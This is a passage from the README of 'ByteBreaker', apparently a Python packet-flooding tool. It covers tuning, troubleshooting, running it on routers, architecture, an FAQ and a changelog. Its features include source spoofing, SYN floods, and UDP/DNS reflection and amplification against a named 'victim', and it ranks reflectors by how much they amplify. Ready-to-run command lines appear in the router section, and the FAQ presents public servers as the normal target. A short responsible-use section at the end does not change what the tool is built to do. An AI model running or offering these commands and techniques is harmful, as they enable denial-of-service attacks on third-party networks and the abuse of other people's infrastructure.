# file descriptors -- one per thread, plus sockets
ulimit -n 1048576
```

Persist them in `/etc/sysctl.d/99-bytebreaker.conf`.

Then, in order of impact:

| Action | Why it helps |
|---|---|
| `--l2 --mmap` | Ring TX removes the per-packet copy and qdisc traversal |
| Raise `--batch` to 256–512 | Fewer syscalls per packet. Biggest win below ring TX. |
| Use wired Ethernet | Wi-Fi retries and adds airtime jitter |
| `--pin` | Keeps workers off each other's cores |
| Stop `irqbalance` for the run | NIC IRQ migration costs more than it saves |
| Pin the NIC IRQ manually | `/proc/irq/*/smp_affinity` |
| Run on a VPS near the target | Home CPE routers die at 100–300k pps |
| `--no-checksum` | ~15% CPU back on TCP |
| Fewer threads, larger batch | 200 threads × 512 batch beats 5000 × 8 |
| `--nice -10` | Preempt competing user work |

> [!CAUTION]
> Do not raise `-t` past a few thousand without also raising `--batch`. Threads without batching only add scheduling cost.

`--mmap` allocates `blocks × frames × frame_size` per thread and clamps its own batch to half the ring. On a host with 500 threads it is a lot of memory for little gain — reserve it for low-thread, high-rate runs.

---

## 16. Troubleshooting

| Symptom | Cause | Fix |
|---|---|---|
| `bash: ./bytebreaker.py: Permission denied` | Not executable, or `noexec` mount | Use `sudo python3 bytebreaker.py …`, or `chmod +x` |
| `sudo: python: command not found` | Used `python` instead of `python3` | Use `python3` |
| Mode shows `PING`, pps under 1k | Not root, or raw sockets blocked | `sudo`, or `setcap cap_net_raw+eip` |
| High `--batch`, low pps | `ENOBUFS` — send buffer too small | Raise `wmem_max`, then `--sndbuf` |
| `Too many open files` | FD limit hit | `ulimit -n 1048576` |
| `--l2` refuses to start | MAC unresolvable, wrong `--iface` | Pass `--iface`, ping the target first to warm ARP |
| `--l2` sends but nothing arrives | Wrong MAC or VLAN mismatch | Check `/proc/net/arp`, confirm segment |
| `--mmap` silently does nothing | Not Linux, not 64-bit, or no `--l2` | Expected; falls back to `sendmmsg` |
| Spoofed run sees no replies | Correct behaviour — replies go elsewhere | Do not use `--spoof` when you need return traffic |
| `--amp` shows `replies 0` | uRPF drop, or reflectors filtered | Try another service, probe first, test another uplink |
| `--amp` shows `replies 0` but reflectors answer normally | Listener blocked or wrong victim IP | Confirm the victim IP |
| Throughput collapses after ~60s | ISP shaping or CPE saturation | Lower `-r`, verify with `ifstat` |
| `Invalid arguments` | A value outside its range | `--dry-run` to see what resolved |
| Worker count confirmation prompt | Over 5000 workers requested | Answer `y`, or reduce `-t` |
| `procs` counter falls over time | Workers dying | Check `dmesg` for OOM; lower `-t` or `--batch` |
| Total pps flat despite more threads | Syscall-bound | Raise `--batch` |

---

## 17. Routers and embedded hosts

A router is a legitimate ByteBreaker host: it already sits on the wire, it is already root, and it has no desktop stealing cycles. It is also small, so almost every default is wrong.

**OpenWrt is the supported path.** The script is pure standard library, so nothing has to be compiled.

```bash
# on the router
opkg update
opkg install python3-light python3-ctypes python3-multiprocessing \
             python3-mmap python3-curses 2>/dev/null

# from your workstation
scp bytebreaker.py root@192.168.1.1:/root/bb/
```

```bash
# on the router
cd /root/bb
python3 bytebreaker.py --selftest

# small footprint, single process, small batch
python3 bytebreaker.py -i 192.168.1.50 -t 40 -P 1 --batch 16 -d 30

# same-subnet layer-2, capped
python3 bytebreaker.py -i 192.168.1.50 --l2 --iface br-lan -t 40 -P 1 --batch 16 -d 30

# amplification from the router
python3 bytebreaker.py -i 203.0.113.9 -l refl.txt --amp dns -t 20 -P 1 --batch 16 -d 60
```

| Constraint | Adjustment |
|---|---|
| 64–256 MB RAM | `-P 1`, `-t 20–50`, `--batch 8–32` |
| Slow MIPS/ARM CPU | skip `--mmap`, skip `--tcp-opts`, prefer `--udp` |
| Flash wear | `--log /tmp/run.csv`, never `/etc` or `/overlay` |
| No curses package | `--no-tui`, or let it fall back automatically |
| Serial console | `--no-tui --json` for line output |
| `br-lan` bridging | `--iface br-lan`; `--l2` targets must be on that bridge |

Other platforms:

- **Entware** (Asus, Keenetic, some NAS): `opkg install python3-light python3-ctypes`, then the same commands.
- **Generic Linux router / Debian mini-PC**: no special handling, but follow [Performance tuning](#15-performance-tuning).
- **MikroTik RouterOS**: no Python in userspace. Use a `container` (RouterOS 7) or run ByteBreaker from a workstation on the same segment.
- **32-bit ARM/MIPS**: `sendmmsg` is disabled automatically (ABI layout differs), so expect `sock.send` rates. `--mmap` needs the 64-bit header size — see the changelog.

Routers make poor *high-rate* senders and excellent *convenient* ones. A 100k pps box behind your desk will not beat a VPS, but it will beat the 300 pps of `ping`.

---

## 18. Architecture

Four cooperating layers.

**Acquisition.** `make_sock()` walks the mode ladder from §7 and returns the first socket that succeeds, plus its mode tag. Failures fall through rather than aborting. A dead socket mid-run triggers the same ladder again; the worker keeps its slot and continues.

**Construction.** `build_slot()` emits one complete wire frame into a `bytearray`: Ethernet if L2, IPv4 always, then the transport header and a random or service-specific payload. Static sums for both checksum regions are computed here and stored alongside the frame, never recomputed. Amplification payloads are generated per datagram by the service builder, so cache-busting identifiers stay fresh.

**Transmission.** Two paths, one layout. `_hot()` patches only the volatile fields — IP ID, source address, source port, sequence, acknowledgement, TTL — then issues one `sendmmsg` for the entire batch. `_hot_ring()` writes the same frames into the TX ring and rings one doorbell per batch. The `iovec` and `mmsghdr` arrays are allocated once per thread and reused; `msg_len` is the only field rewritten per call.

**Accounting.** Each thread owns one slot in a shared `multiprocessing.Array`. Writes are `+=` on that slot only, so the hot path takes no lock and no semaphore. The parent sums slots once per interval and renders the display. In `--amp` mode a separate listener process adds a reply counter and a per-reflector byte counter; those are the only numbers the tool trusts about the far side.

Process supervision is separate: the parent reaps dead workers and respawns into the same index, unless `--no-respawn`. Index preservation matters because the accounting array is indexed by worker.

Memory is bounded deliberately. Each thread holds `batch × packet_size` bytes of buffers, clamped to roughly 2 MiB; 500 threads at `--batch 64` and 1472 bytes is ~47 MB.

---

## 19. Comparison with other tools

| Tool | Language | Batched TX | Ring TX | Spoof | L2 | Amplification | Deps | Notes |
|---|---|---|---|---|---|---|---|---|
| **ByteBreaker** | Python | Yes (`sendmmsg`) | Yes | Yes | Yes | Yes, self-measuring | None | Slower per-core than C, no build step, readable |
| `hping3` | C | No | No | Yes | No | No | None | Classic, per-packet syscalls, unmaintained |
| `scapy` | Python | No | No | Yes | Partial | No | Many | Extremely flexible, very slow for volume |
| `mz` | C | No | No | Yes | Yes | No | libpcap | Fast, packet-craft focused, no scheduler |
| `t50` | C | Partial | No | Yes | Yes | No | None | Multi-protocol, dormant |
| `iperf3` | C | N/A | N/A | No | No | No | None | Measures capacity, does not flood |

ByteBreaker is not the fastest tool in existence and does not claim to be. A tuned C engine will beat it. What it offers is C-adjacent throughput from a file you can read, modify, and re-run without a toolchain — plus an amplification path that tells you whether it is working instead of asking you to believe a table.

---

## 20. Limits and honest expectations

- **Your uplink.** A gigabit line does not deliver a gigabit of flood; replies and ACKs consume headroom too.
- **Your ISP.** Residential links cap packet rate long before bit rate. A gigabit of 64-byte packets is 1.4 Mpps; almost no home line sustains that.
- **One core, one TX queue.** Raw transmission is softirq-bound. A single core tops out near 500k–1M pps on good silicon.
- **Spoofing forfeits replies.** Return traffic goes to addresses you do not own.
- **Spoofing dies behind uRPF.** Strict ingress filtering drops forged sources before they leave the path.
- **Amplification ratios are other people's infrastructure.** A reflector you ranked yesterday can be filtered today.
- **Reflectors rate-limit.** Many resolvers cap per-source queries; the victim's source is one source.
- **Windows is slower.** No `sendmmsg`, no `AF_PACKET`. 5–10× below Linux on identical hardware.
- **L2 is same-subnet.** Off-subnet needs the gateway MAC.
- **`--mmap` is 64-bit Linux only.** Everywhere else it silently falls back.
- **Python's GIL.** Threads only parallelise because `send` releases the GIL. CPU-side work still serialises per process, which is why `-P` matters more than `-t` for craft-heavy configurations.

A tuned single VPS realistically reaches a few hundred thousand pps. Above that means dedicated hardware and a serious NIC.

---

## 21. FAQ

<details>
<summary><strong>Does this need root?</strong></summary>

For raw sockets, yes. `setcap cap_net_raw+eip` on the interpreter is an equivalent grant. Without either, expect the `ping` fallback.
</details>

<details>
<summary><strong>Can I aim it at a public server?</strong></summary>

Yes, that is the normal case. Keep durations short and use `-r` on shared infrastructure.
</details>

<details>
<summary><strong>Why does <code>--spoof</code> want a range?</strong></summary>

It does not require one — the local address is used by default. But a single spoofed address only defeats per-IP accounting if it is not yours, and a range spreads state across many buckets.
</details>

<details>
<summary><strong>ICMP, UDP, or SYN?</strong></summary>

ICMP to confirm reachability, UDP to stress sockets and conntrack, SYN to exhaust connection state. `--mix` when unsure.
</details>

<details>
<summary><strong>How do I know amplification is working?</strong></summary>

The `replies` counter and the `amp x` factor come from a raw listener watching for traffic to the victim. If `replies` sits at zero, nothing is coming back. Run `--amp-probe` first and keep only reflectors that score.
</details>

<details>
<summary><strong>Why is <code>--batch</code> capped at 1024?</strong></summary>

Past that, `sendmmsg` returns partial counts often enough that the retry loop costs more than the syscalls saved.
</details>

<details>
<summary><strong>Why did <code>--batch</code> change on its own?</strong></summary>

The template budget is clamped to ~2 MiB per thread. `--dry-run` prints the value that survived.
</details>

<details>
<summary><strong>Does it track connections or retransmit?</strong></summary>

No. It is stateless. Nothing is expected to complete a handshake.
</details>

<details>
<summary><strong>Can it do IPv6?</strong></summary>

Not yet. See the [Roadmap](#23-roadmap).
</details>

<details>
<summary><strong>Why is <code>--godmode</code> sometimes slower than hand-tuned flags?</strong></summary>

It allocates aggressively and forces fragmentation. On a host with few cores or little RAM, a manual `--batch 256 --hardcore` outperforms it.
</details>

<details>
<summary><strong>Can I run two instances at once?</strong></summary>

Yes, but they compete for the same softirq budget. Split by interface or by `--mark` instead.
</details>

<details>
<summary><strong>Can it run on a router?</strong></summary>

Yes — see [Routers and embedded hosts](#17-routers-and-embedded-hosts). Expect tens of thousands of pps, not hundreds of thousands.
</details>

---

## 22. Glossary

| Term | Meaning |
|---|---|
| **pps** | Packets per second |
| **Mbps** | Megabits per second at wire size |
| **Raw socket** | Socket with user-supplied headers, needs `CAP_NET_RAW` |
| **`IP_HDRINCL`** | Option telling the kernel the user supplies the IP header |
| **`sendmmsg`** | Linux syscall sending many datagrams in one call |
| **`AF_PACKET`** | Linux address family for direct L2 frame access |
| **`PACKET_TX_RING`** | Pre-mapped ring of frame slots the kernel transmits from |
| **`PACKET_QDISC_BYPASS`** | Skips the qdisc on layer-2 transmit |
| **Softirq** | Kernel deferred-work context that handles TX completion |
| **`ENOBUFS`** | Send buffer full; the packet was dropped |
| **Spoofing** | Supplying a source address that is not locally assigned |
| **Reflection** | Making a third party answer a spoofed request |
| **Amplification factor** | Reply bytes divided by request bytes |
| **uRPF** | Unicast reverse-path forwarding; drops forged sources |
| **SYN backlog** | Queue of half-open connections awaiting completion |
| **Conntrack** | Netfilter's connection state table |
| **Fragmentation** | Splitting one datagram across several IP packets |
| **`SO_MARK`** | Socket tag for routing and firewall rules |

---

## 23. Roadmap

- [ ] IPv6 transmission (raw, kernel-header)
- [ ] VLAN tag injection in `--l2` mode
- [ ] Reflector auto-discovery per service
- [ ] `SO_TXTIME` pacing for sub-millisecond inter-packet gaps
- [ ] Per-target rate curves rather than one global cap
- [ ] Graceful profile save/load
- [ ] Optional C accelerator for the checksum path
- [ ] Ring TX for `IPPROTO_RAW` sockets, not just `AF_PACKET`

---

## 24. Changelog

<details open>
<summary><strong>2.1 — Resonance</strong></summary>

- **Amplification engine**: 12 UDP reflection services, spoofed victim source, cache-busting payload builders
- **Reply listener**: raw UDP capture of traffic to the victim, real reply pps and measured amplification factor, per-reflector ranking
- **`--amp-probe`**: measure reflectors before committing
- **`PACKET_TX_RING` transmit path** (`--mmap`) with automatic fallback, `PACKET_QDISC_BYPASS`
- **curses dashboard** with pause, sparkline, per-target and per-reflector tables
- **`--probe`** (ICMP RTT, TCP state) and **`--pmtu`** (DF binary search)
- **Token-bucket pacer** for `-r`, per packet, not per burst
- **`--report`** JSON summary; **`--json`** NDJSON stream
- **`--icmp-type timestamp|mask`**, **`--df`**, **`--urg`**, **`--profile`**
- Randomised TCP acknowledgements with checksum folding
- Memory-aware batch clamp
- Fixed: targets were packed as strings into `4s` fields, crashing on Python 3.14
- Fixed: odd-length payloads corrupted transport checksums
- Fixed: `--window` and `--ttl-jitter` were parsed but never applied
- Fixed: fragmentation plus jumbo overflowed the 65535-byte datagram limit
- Fixed: respawn reused a live worker index and corrupted accounting
- Removed: `--no-hdrincl`, `--auto`, `--burst`, `--pool`, `--ip-id` (see §4)
- 32-bit hosts need `TPACKET_HDRLEN = 32`; 64-bit hosts use 48

</details>

<details>
<summary><strong>2.0 — Godmode</strong></summary>

- Added `sendmmsg` batching (up to 1024 packets per syscall)
- Added full user-space header construction with source spoofing
- Added `AF_PACKET` layer-2 mode
- Added TCP flags, `--tcp-opts`, `--mix`, `--frag`
- Replaced per-burst locking with lock-free per-thread counters
- One socket per thread instead of a shared pool of 128
- Added `--bench`, `--dry-run`, `--stats-json`
- Incremental checksum engine

</details>

<details>
<summary><strong>1.0 — Initial</strong></summary>

- ICMP and raw UDP flooding
- Multi-process, multi-thread worker model
- CSV statistics, CPU pinning, interface binding

</details>

---

## 25. Responsible use

ByteBreaker is experimental and sends high-volume traffic. Use it on hosts you own or have permission to test.

- Keep runs short on shared infrastructure — 30 to 120 seconds is plenty.
- Prefer `-r` on third-party endpoints; uncapped is for lab and dedicated hosts.
- Amplification sends *from* your address but *arrives* elsewhere. Confirm the victim's owner knows why their link is full.
- Read the target's fair-use or AUP before a long run.
- Verify on the target (`nstat`, `ss -s`, `ifstat`), not only on your side.

You are responsible for complying with applicable laws and network policies.

---

## 26. Project status

**Experimental research project.**

Not independently audited. Not approved for production deployment. The wire format is correct, the scheduler is stable, the amplification numbers are measured, and the throughput numbers are real — but treat it as a research instrument, not infrastructure.

---

## 27. Contributing

```bash
git checkout -b feature/your-thing
# keep it standard-library only
# keep the hot path lock-free
python3 -m py_compile bytebreaker.py
sudo python3 bytebreaker.py --selftest
```

Requirements for a merge: no new dependencies, no per-packet syscalls in `_hot()` or `_hot_ring()`, and `--bench` numbers in the pull request showing no regression.

Bug reports should include `--dry-run` output, kernel version, NIC model, architecture, and the `--bench` result.

---

## 28. License

MIT. See [LICENSE](LICENSE).

---

## 29. Credits

Developed under the **UNFORGOUND** research identity.

<div align="center">
<br>
<strong>U N F O R G O U N D</strong><br>
<sub>Build the packet. Own the wire.</sub>
<br><br>
<sub>No dependencies. No build step. No excuses.</sub>
</div>
